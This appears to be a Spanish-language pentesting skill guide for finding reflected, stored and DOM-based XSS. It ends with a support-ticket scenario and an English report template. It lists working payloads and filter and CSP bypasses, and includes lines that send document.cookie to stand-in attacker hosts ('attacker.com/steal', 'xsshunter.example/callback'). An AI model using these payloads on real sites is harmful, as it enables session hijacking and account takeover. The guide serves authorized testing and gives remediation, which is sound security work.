---
name: pruebas-de-vulnerabilidades-xss
description: Evalúa aplicaciones web en busca de Cross-Site Scripting reflejado,
  almacenado y basado en DOM inyectando cargas útiles de JavaScript con Burp Suite
  (extensiones XSS, Active Scan++) y herramientas del navegador, omitiendo luego
  la sanitización y CSP para demostrar el secuestro de sesión y la suplantación de
  usuarios. Úselo para pruebas de inyección del lado del cliente OWASP WSTG o al
  evaluar la cobertura de sanitización de entradas y codificación de salidas.
domain: cybersecurity
subdomain: penetration-testing
tags:
- XSS
- cross-site-scripting
- seguridad-del-lado-del-cliente
- OWASP-A03
- inyeccion-JavaScript
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1055
---
# Pruebas de vulnerabilidades XSS

## Cuándo utilizar

- Al probar aplicaciones web en busca de vulnerabilidades de inyección del lado del cliente como parte de las pruebas OWASP WSTG
- Al evaluar la eficacia de la sanitización de entrada y la codificación de salida en todas las funciones de la aplicación
- Al evaluar la protección proporcionada por los encabezados Content Security Policy (CSP) frente a la explotación XSS
- Al demostrar el impacto de XSS mediante secuestro de sesión, robo de credenciales o superposición de phishing a las partes interesadas
- Al probar aplicaciones de página única (React, Angular, Vue) en busca de XSS basado en DOM en el enrutamiento y renderizado del lado del cliente

**No utilizar** contra aplicaciones sin autorización por escrito, para desplegar cargas útiles XSS persistentes que afecten a usuarios reales ni para exfiltrar tokens de sesión reales de entornos de producción.

## Requisitos previos

- Alcance autorizado que defina la aplicación web objetivo y las actividades de prueba aceptables
- Burp Suite Professional con extensiones enfocadas en XSS (XSS Validator, Reflector, Active Scan++)
- Navegador con herramientas de desarrollo y extensiones de prueba XSS (HackBar, XSS Hunter)
- XSS Hunter o Burp Collaborator para verificación de cargas útiles fuera de banda
- Listas de cargas útiles XSS de SecLists y cargas útiles personalizadas para escenarios de omisión de WAF

> **Aviso legal:** Esta habilidad es solo para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o sin permiso por escrito para probar es ilegal y puede violar leyes de fraude informático.

## Flujo de trabajo

### Paso 1: Mapeo de entradas y salidas

Mapee cada ubicación donde la entrada del usuario ingresa y es renderizada por la aplicación:

- **Entradas reflejadas**: Pruebe cada parámetro URL, campo de búsqueda, mensaje de error y valor de encabezado HTTP que se refleje en la respuesta
- **Entradas almacenadas**: Identifique funciones donde la entrada se guarda y se muestra posteriormente: perfiles de usuario, comentarios, publicaciones de foro, nombres de archivo, tickets de soporte y mensajes de chat
- **Entradas DOM**: Identifique JavaScript del lado del cliente que lea de `location.hash`, `location.search`, `document.referrer`, `window.name`, `postMessage` o `localStorage` y escriba en el DOM
- **Identificación del contexto de salida**: Para cada entrada reflejada, determine el contexto de renderizado:
  - Cuerpo HTML: `<div>USER_INPUT</div>`
  - Atributo HTML: `<input value="USER_INPUT">`
  - Cadena JavaScript: `var x = 'USER_INPUT';`
  - Contexto URL: `<a href="USER_INPUT">`
  - Contexto CSS: `<div style="color: USER_INPUT">`

### Paso 2: Pruebas de XSS reflejado

Pruebe los puntos de inyección reflejados con cargas útiles apropiadas para cada contexto:

- **Contexto de cuerpo HTML**: `<script>alert(document.domain)</script>`, `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`
- **Contexto de atributo HTML**: `" onfocus=alert(1) autofocus="`, `" onmouseover=alert(1) "`, `"><script>alert(1)</script>`
- **Contexto de cadena JavaScript**: `';alert(1)//`, `\';alert(1)//`, `</script><script>alert(1)</script>`
- **Contexto URL/href**: `javascript:alert(1)`, `data:text/html,<script>alert(1)</script>`
- **Dentro de comentarios HTML**: `--><script>alert(1)</script><!--`
- **Cargas útiles de omisión de filtros** (cuando las básicas están bloqueadas):
  - Variación de mayúsculas: `<ScRiPt>alert(1)</sCrIpT>`
  - Manejadores de eventos: `<details open ontoggle=alert(1)>`
  - SVG: `<svg><animate onbegin=alert(1) attributeName=x>`
  - Codificación: `<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>`

### Paso 3: Pruebas de XSS almacenado

Pruebe puntos de almacenamiento persistente que rendericen la entrada a otros usuarios:

- Envíe cargas útiles XSS a cada campo de entrada almacenado identificado en el Paso 1
- Use un identificador único en cada carga útil para rastrear qué entradas se activan: `<script>alert('XSS-PROFILE-001')</script>`
- Revise todas las ubicaciones donde se renderiza la entrada almacenada (la misma entrada puede aparecer en varias páginas)
- Pruebe funciones de carga de archivos con archivos HTML que contengan JavaScript, archivos SVG con scripts incrustados y nombres de archivo con cargas útiles XSS
- Pruebe editores de texto enriquecido inyectando cargas útiles en modo HTML sin procesar o manipulando los datos POST después de que el editor del cliente sanitice
- Use cargas útiles de XSS Hunter (`"><script src=https://yourxsshunter.xss.ht></script>`) para XSS almacenado ciego donde la carga útil se dispara en un panel de administración o herramienta interna a la que no tiene acceso directo

### Paso 4: Pruebas de XSS basado en DOM

Analice el JavaScript del lado del cliente en busca de manipulación insegura del DOM:

- **Identificación de fuentes**: Busque en JavaScript fuentes peligrosas que lean entradas controladas por el atacante:
  - `document.location`, `document.URL`, `document.referrer`
  - `location.hash`, `location.search`, `location.href`
  - `window.name`, datos de eventos `postMessage`
- **Identificación de sumideros**: Busque sumideros peligrosos que escriban en el DOM:
  - `innerHTML`, `outerHTML`, `document.write()`, `document.writeln()`
  - `eval()`, `setTimeout()`, `setInterval()`, `Function()`
  - `element.setAttribute()` con manejadores de eventos, `jQuery.html()`, `.append()`, `v-html` (Vue), `dangerouslySetInnerHTML` (React)
- **Rastrear el flujo de datos**: Siga la ruta desde la fuente hasta el sumidero. Si una entrada controlada por el usuario llega a un sumidero peligroso sin sanitización adecuada, existe XSS en DOM.
- **Pruebas específicas de frameworks**: Pruebe `dangerouslySetInnerHTML` de React, inyección de plantillas Angular (`{{constructor.constructor('alert(1)')()}}`), directiva `v-html` de Vue

### Paso 5: Omisión de CSP y explotación avanzada

Pruebe la eficacia de Content Security Policy y demuestre el impacto real:

- **Análisis de CSP**: Revise el encabezado CSP en busca de debilidades:
  - `unsafe-inline` en `script-src` permite scripts en línea
  - `unsafe-eval` permite `eval()` y funciones similares
  - Dominios comodín (`*.googleapis.com`) pueden alojar endpoints JSONP utilizables para omitir CSP
  - `base-uri` no configurado permite inyección de etiquetas `<base>` para redirigir cargas relativas de scripts
- **Omisión mediante JSONP**: Si CSP permite un dominio con endpoints JSONP, use `<script src="https://allowed-domain.com/jsonp?callback=alert(1)"></script>`
- **Demostración de impacto**:
  - Secuestro de sesión: `<script>new Image().src="https://attacker.com/steal?c="+document.cookie</script>`
  - Phishing de credenciales: Inyecte una superposición de formulario de inicio de sesión falso que envíe al servidor del atacante
  - Registro de pulsaciones: Inyecte JavaScript que capture las teclas presionadas en la página
  - Toma de cuenta: Use XSS para cambiar el correo electrónico de la víctima y activar un restablecimiento de contraseña

## Conceptos clave

| Término | Definición |
|---------|------------|
| **XSS reflejado** | XSS no persistente donde la carga útil inyectada se incluye en la respuesta del servidor a la misma solicitud, requiriendo que la víctima haga clic en una URL manipulada |
| **XSS almacenado** | XSS persistente donde la carga útil se guarda en el servidor y se sirve a otros usuarios que ven la página afectada |
| **XSS basado en DOM** | XSS que ocurre completamente en el navegador cuando JavaScript del cliente lee datos controlados por el atacante y los escribe en un sumidero DOM peligroso |
| **Content Security Policy** | Encabezado de respuesta HTTP que restringe desde qué fuentes el navegador puede cargar scripts, estilos y otros recursos, proporcionando defensa en profundidad contra XSS |
| **Codificación de salida** | Conversión de caracteres especiales a sus entidades HTML equivalentes (p. ej., `<` a `&lt;`) para evitar que el navegador interprete la entrada del usuario como código |
| **Sumidero (Sink)** | Una función JavaScript o propiedad DOM que puede provocar ejecución de código o renderizado HTML si los datos controlados por el atacante llegan a ella sin sanitizar |

## Herramientas y sistemas

- **Burp Suite Professional**: Proxy HTTP con escaneo activo para XSS reflejado y almacenado, además de Repeater e Intruder para pruebas manuales de cargas útiles
- **XSS Hunter**: Servicio alojado que genera cargas útiles que envían capturas de pantalla, cookies y contenido del DOM al activarse, esencial para XSS almacenado ciego
- **DOMPurify**: Biblioteca de sanitización del lado del cliente utilizada por los desarrolladores para prevenir XSS; los evaluadores deben probar técnicas de omisión frente a la versión desplegada
- **Herramientas de desarrollo del navegador**: Pestañas Consola, Red y Elementos para rastrear flujos de datos XSS en DOM y probar cargas útiles en tiempo real

## Escenarios comunes

### Escenario: XSS almacenado en sistema de tickets de soporte al cliente

**Contexto**: Una plataforma de comercio electrónico tiene un sistema de soporte al cliente donde los clientes envían tickets que los agentes ven en un panel administrativo interno. El formulario acepta formato HTML.

**Enfoque**:
1. Enviar un ticket de soporte con una carga útil única de XSS Hunter en la descripción del ticket
2. La carga útil se activa cuando un agente de soporte ve el ticket en el panel administrativo, enviando una llamada de retorno con la cookie de sesión del agente, el DOM de la página y una captura de pantalla
3. Usar la cookie de sesión administrativa capturada para acceder al panel como el agente de soporte
4. Desde el panel administrativo, acceder a registros de clientes, datos de pedidos y funcionalidad de reembolsos
5. Documentar la cadena de ataque: cliente envía ticket -> agente ve ticket -> XSS se dispara -> sesión robada -> panel administrativo comprometido
6. Probar si CSP habría prevenido el ataque (en este caso, no había encabezado CSP presente)

**Errores comunes**:
- Probar solo `<script>alert(1)</script>` y pasar por alto XSS que se activa mediante manejadores de eventos o en contextos no HTML
- No probar XSS almacenado en funciones que se renderizan para usuarios administrativos (tickets de soporte, perfiles vistos por administradores)
- Ignorar XSS basado en DOM en aplicaciones de página única donde el código del servidor es seguro pero el renderizado del cliente es vulnerable
- No comprobar XSS en encabezados HTTP (`Referer`, `User-Agent`) que pueden registrarse y mostrarse en paneles de administración

## Formato de salida

```
## Finding: Stored XSS in Support Ticket Description

**ID**: XSS-002
**Severity**: High (CVSS 8.1)
**Affected URL**: POST /api/tickets (submission), GET /admin/tickets/8847 (trigger)
**Parameter**: description (POST body)
**XSS Type**: Stored (persistent)

**Description**:
The support ticket description field does not sanitize HTML input before storing
it in the database. When a support agent views the ticket in the admin panel, the
unsanitized HTML is rendered in the agent's browser, allowing arbitrary JavaScript
execution in the context of the admin application.

**Proof of Concept**:
Submitted ticket with payload:
<img src=x onerror="fetch('https://xsshunter.example/callback?c='+document.cookie)">

The payload fired when the agent viewed the ticket, exfiltrating the admin session
cookie to the XSS Hunter server.

**Impact**:
An attacker can steal the session tokens of support agents and administrators,
gaining access to the admin panel with privileges to view customer PII, process
refunds, and modify orders. Affects all 23 support agents who view customer tickets.

**Remediation**:
1. Implement output encoding using a context-aware library (OWASP Java Encoder,
   DOMPurify for client-side rendering)
2. Deploy Content Security Policy header:
   Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
3. Set HttpOnly flag on session cookies to prevent JavaScript access
4. Sanitize HTML input server-side using a whitelist approach (allow only safe tags)
```
